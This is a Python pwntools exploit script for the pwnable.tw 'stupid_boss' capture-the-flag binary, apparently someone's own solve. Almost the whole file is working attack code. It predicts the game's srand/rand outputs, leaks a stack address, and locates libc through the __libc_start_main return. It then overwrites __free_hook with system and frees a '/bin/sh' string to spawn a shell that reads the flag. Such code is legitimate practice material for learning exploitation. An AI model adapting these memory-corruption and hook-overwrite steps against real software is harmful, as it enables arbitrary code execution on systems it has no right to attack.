#!/usr/bin/env python3
# stupid_boss exploit: stack leak -> libc (from __libc_start_main ret) -> __free_hook=system -> shell
import re, time, struct, traceback, sys
from pwn import *
from ctypes import CDLL

context.arch = 'amd64'
context.log_level = 'warn'
context.timeout = 15

BASE_S = 0x44444444
INC = 4444
libc_c = CDLL('libc.so.6')

REMOTE = '-r' in sys.argv
RUN = '/home/folly/ctf/pwnable.tw/stupid_boss/run'
LIBS = f'.:{RUN}/root/usr/lib/x86_64-linux-gnu:{RUN}/root/lib/x86_64-linux-gnu'

LIBC_STARTMAIN_RET = 0x20830   # __libc_start_main+0xf0 return address on stack
FREE_HOOK = 0x3c57a8
SYSTEM_OFF = 0x45390
MAX_ATTEMPTS = 3


class Game:
    def __init__(self):
        self.skills = {k: 0 for k in ('ASM', 'C', 'Ruby', 'Java', 'Python', 'Javascript')}
        self.minions = 0
        self.created = {'trojan': False, 'web': False}
        if REMOTE:
            self.p = remote('chall.pwnable.tw', 10409)
        else:
            self.p = process([f'{RUN}/ld-2.23.so', '--library-path', LIBS, f'{RUN}/stupid'], cwd=RUN)

    def close(self):
        try: self.p.close()
        except Exception: pass

    # ---- io helpers ----
    def ru(self, marker, t=15, tag=''):
        data = self.p.recvuntil(marker, timeout=t)
        ok = any(m in data for m in marker) if isinstance(marker, (tuple, list)) else marker in data
        if not ok:
            raise RuntimeError(f'recvuntil {marker!r} timed out ({tag}); got {data[-300:]!r}')
        if b'Invalid choice' in data:
            raise RuntimeError(f'menu spam during {tag}: {data[-300:]!r}')
        return data

    def sd(self, data, tag=''):
        self.p.sendline(data)

    def snd(self, data):
        self.p.send(data)

    # ---- RNG ----
    @staticmethod
    def pred_minion(n):
        libc_c.srand(BASE_S + INC * n)
        return [libc_c.rand() % 5 for _ in range(5)]

    @staticmethod
    def pred_king(t):
        libc_c.srand(t)
        return libc_c.rand() % 5

    # ---- fighting ----
    def fight(self):
        buf = self.ru(b'Please enter number 1 :', tag='fight-start')
        is_minion = b'King of the' not in buf
        if is_minion:
            self.minions += 1
            nums = self.pred_minion(self.minions)
        for i in range(5):
            if i > 0:
                self.ru(f'Please enter number {i+1} :'.encode(), tag=f'round{i+1}')
            if is_minion:
                self.sd(str((nums[i] + 1) % 5).encode())
            else:
                now = time.time(); t = int(now); frac = now - t
                pref = t + 1 if frac > 0.7 else t
                self.sd(str((self.pred_king(pref) + 1) % 5).encode())

    def handle_creation(self, kind):
        log.warning('BOSS CREATION: %s', kind)
        if kind == 'trojan':
            self.ru(b'Your choice: ', tag='trojan slot1'); self.sd(b'2')      # C
            self.ru(b'Ratio: ', tag='trojan ratio1'); self.sd(b'+')           # stack leak
            self.ru(b'Your choice: ', tag='C std'); self.sd(b'1')
            self.ru(b'Your choice: ', tag='trojan slot2'); self.sd(b'1')      # ASM
            self.ru(b'Ratio: ', tag='trojan ratio2'); self.sd(b'100')
            self.ru(b'architecture of the ASM: ', tag='arch'); self.sd(b'x86')
        else:
            self.ru(b'Your choice: ', tag='web slot1'); self.sd(b'1')         # Ruby
            self.ru(b'Ratio: ', tag='web ratio1'); self.sd(b'100')
            self.ru(b'version number: ', tag='ruby ver'); self.sd(b'2.0')
            self.ru(b'Your choice: ', tag='web slot2'); self.sd(b'2')         # Java
            self.ru(b'Ratio: ', tag='web ratio2'); self.sd(b'100')
            self.ru(b'version number: ', tag='java ver'); self.sd(b'2.0')
        self.created[kind] = True

    def after_fight(self):
        buf = self.ru((b'* 1. Check status', b'Here comes the stupid bosses'), tag='after-fight')
        for amt, lang in re.findall(rb'You gain (\d+) (\w+) exp', buf):
            self.skills[lang.decode()] += int(amt)
        if b'Here comes the stupid bosses' in buf:
            line = self.p.recvline(timeout=5)
            if b'trojan' in line: kind = 'trojan'
            elif b'website' in line: kind = 'web'
            else: raise RuntimeError(f'unknown boss kind: {line!r}')
            self.handle_creation(kind)
        self.ru(b'Your choice: ', tag='main-menu')

    def grind(self):
        self.ru(b'Your choice: ', tag='first menu')
        while not (self.created['trojan'] and self.created['web']):
            if self.minions > 200: raise RuntimeError('grind cap')
            self.sd(b'2'); self.fight(); self.after_fight()

    # ---- read primitive (trojan slot0 C, slot1 ASM) ----
    @staticmethod
    def dbl(addr):
        return repr(struct.unpack('<d', struct.pack('<Q', addr))[0])

    def read_cstr(self, addr):
        self.sd(b'3'); self.ru(b'<w/t/m> : '); self.sd(b't')
        self.ru(b'Your choice: '); self.sd(b'2')
        self.ru(b'Your choice: '); self.sd(b'3')            # C -> Python just_edit
        self.ru(b'Ratio: '); self.sd(b'100')
        self.ru(b'version number: '); self.sd(self.dbl(addr).encode())
        self.ru(b'Your choice: '); self.sd(b'1')            # ASM -> ASM
        self.ru(b'Ratio: '); self.sd(b'100')
        self.ru(b'architecture of the ASM: '); self.sd(b'x86')
        self.ru(b'Your choice: '); self.sd(b'1')            # show info
        out = self.ru(b'1. Show project language details', tag='info out')
        self.ru(b'Your choice: '); self.sd(b'3')            # back
        self.ru(b'Your choice: ', tag='main menu')
        m = re.search(rb'C standard version: (.*?)\nLanguage: ASM', out, re.S)
        if not m:
            raise RuntimeError(f'read parse failed: {out!r}')
        s = m.group(1)
        # the capture carries one extra '\n' from the output separator
        if s.endswith(b'\n'):
            s = s[:-1]
        return s

    def read_qword(self, addr):
        buf = b''
        off = 0
        while off < 8:
            s = self.read_cstr(addr + off)
            if s:
                take = s[:8 - off]
                buf += take
                off += len(take)
            else:
                buf += b'\x00'
                off += 1
        return struct.unpack('<Q', buf)[0]

    def show_trojan(self):
        self.ru(b'Your choice: ', tag='proj menu'); self.sd(b'1', tag='show')
        out = self.ru(b'1. Show project language details', tag='info out')
        self.ru(b'Your choice: ', tag='proj menu2'); self.sd(b'3', tag='back')
        self.ru(b'Your choice: ', tag='main menu')
        return out

    # ---- exploit stages ----
    def find_libc(self, leak):
        for off in range(-0x100, 0x300, 8):
            addr = leak + off
            s = self.read_cstr(addr)
            b0 = s[0] if len(s) > 0 else 0
            b1 = s[1] if len(s) > 1 else 0
            if (b0 | (b1 << 8)) & 0xfff != LIBC_STARTMAIN_RET & 0xfff:
                continue
            q = self.read_qword(addr)
            if q & 0xfff != LIBC_STARTMAIN_RET & 0xfff:
                continue
            libc = q - LIBC_STARTMAIN_RET
            if not (0x100000000000 <= libc < 0x800000000000):
                continue
            log.warning('libc candidate: leak%+#x q=%#x base=%#x', off, q, libc)
            if self.read_cstr(libc)[:4] == b'\x7fELF':
                return libc
            log.warning('candidate rejected')
        raise RuntimeError('libc anchor not found')

    def web_write_chain(self, free_hook, system):
        self.sd(b'3'); self.ru(b'<w/t/m> : '); self.sd(b'w')
        self.ru(b'Your choice: '); self.sd(b'2')            # change
        # slot0 Ruby -> Javascript (incompatible: new L_Javascript, alloc+read)
        self.ru(b'Your choice: '); self.sd(b'3')
        self.ru(b'Ratio: '); self.sd(b'100')
        self.ru(b'javascript engine: '); self.snd(b'A' * 20)
        # slot1 Java -> Java
        self.ru(b'Your choice: '); self.sd(b'2')
        self.ru(b'Ratio: '); self.sd(b'100')
        self.ru(b'version number: '); self.sd(b'2.0')
        # slot0 Javascript -> Java just_edit: %lf writes version = target
        self.ru(b'Your choice: '); self.sd(b'2')
        self.ru(b'Your choice: '); self.sd(b'2')
        self.ru(b'Ratio: '); self.sd(b'100')
        self.ru(b'version number: '); self.sd(self.dbl(free_hook).encode())
        self.ru(b'Your choice: '); self.sd(b'2')
        self.ru(b'Ratio: '); self.sd(b'100')
        self.ru(b'version number: '); self.sd(b'2.0')
        # slot0 Java -> Javascript just_edit: read(0, version, 20)
        self.ru(b'Your choice: '); self.sd(b'2')
        self.ru(b'Your choice: '); self.sd(b'3')
        self.ru(b'Ratio: '); self.sd(b'100')
        self.ru(b'javascript engine: '); self.snd(p64(system) + b'B' * 12)
        self.ru(b'Your choice: '); self.sd(b'2')
        self.ru(b'Ratio: '); self.sd(b'100')
        self.ru(b'version number: '); self.sd(b'2.0')
        self.ru(b'Your choice: '); self.sd(b'3')            # back
        self.ru(b'Your choice: ', tag='main menu')

    def trigger(self):
        # put a long /bin/sh string into the ASM slot's heap std::string
        self.sd(b'3'); self.ru(b'<w/t/m> : '); self.sd(b't')
        self.ru(b'Your choice: '); self.sd(b'2')
        self.ru(b'Your choice: '); self.sd(b'2')            # slot0 C
        self.ru(b'Ratio: '); self.sd(b'100')
        self.ru(b'Your choice: '); self.sd(b'1')            # C std
        self.ru(b'Your choice: '); self.sd(b'1')            # slot1 ASM
        self.ru(b'Ratio: '); self.sd(b'100')
        self.ru(b'architecture of the ASM: '); self.sd(b'/bin/sh;AAAAAAAAAAAA')
        self.ru(b'Your choice: '); self.sd(b'3')
        self.ru(b'Your choice: ', tag='main menu2')
        # replace ASM slot with C -> delete -> free(arch) -> system()
        self.sd(b'3'); self.ru(b'<w/t/m> : '); self.sd(b't')
        self.ru(b'Your choice: '); self.sd(b'2')
        self.ru(b'Your choice: '); self.sd(b'2')            # slot0 C
        self.ru(b'Ratio: '); self.sd(b'100')
        self.ru(b'Your choice: '); self.sd(b'1')            # C std
        self.ru(b'Your choice: '); self.sd(b'2')            # slot1 -> C (incompatible) => free(arch)
        log.warning('TRIGGERED')
        time.sleep(0.3)

    def flag(self):
        if REMOTE:
            self.p.sendline(b'cat flag 2>/dev/null; cat /home/*/flag* 2>/dev/null; ls; echo SHELL_OK')
        else:
            self.p.sendline(b'id; echo SHELL_OK')
        out = self.p.recvrepeat(3)
        return out

    def run(self):
        self.grind()
        log.warning('BOTH CREATED skills=%s minions=%d', self.skills, self.minions)
        self.sd(b'3'); self.ru(b'<w/t/m> : '); self.sd(b't')
        out = self.show_trojan()
        leak = int(re.search(rb'Ratio: (\d+) %', out).group(1))
        log.warning('STACK LEAK %#x', leak)
        libc = self.find_libc(leak)
        log.warning('LIBC %#x', libc)
        system = libc + SYSTEM_OFF
        free_hook = libc + FREE_HOOK
        self.web_write_chain(free_hook, system)
        log.warning('WROTE __free_hook=%#x', system)
        self.trigger()
        out = self.flag()
        print('==== SHELL OUTPUT ====')
        print(out.decode('utf-8', 'replace'))
        if b'SHELL_OK' not in out:
            raise RuntimeError('no shell')
        return out


def main():
    last = None
    for attempt in range(1, MAX_ATTEMPTS + 1):
        g = Game()
        try:
            g.run()
            return
        except Exception as e:
            last = e
            log.warning('attempt %d failed: %s', attempt, e)
        finally:
            g.close()
    raise last

try:
    main()
except Exception:
    traceback.print_exc(); raise
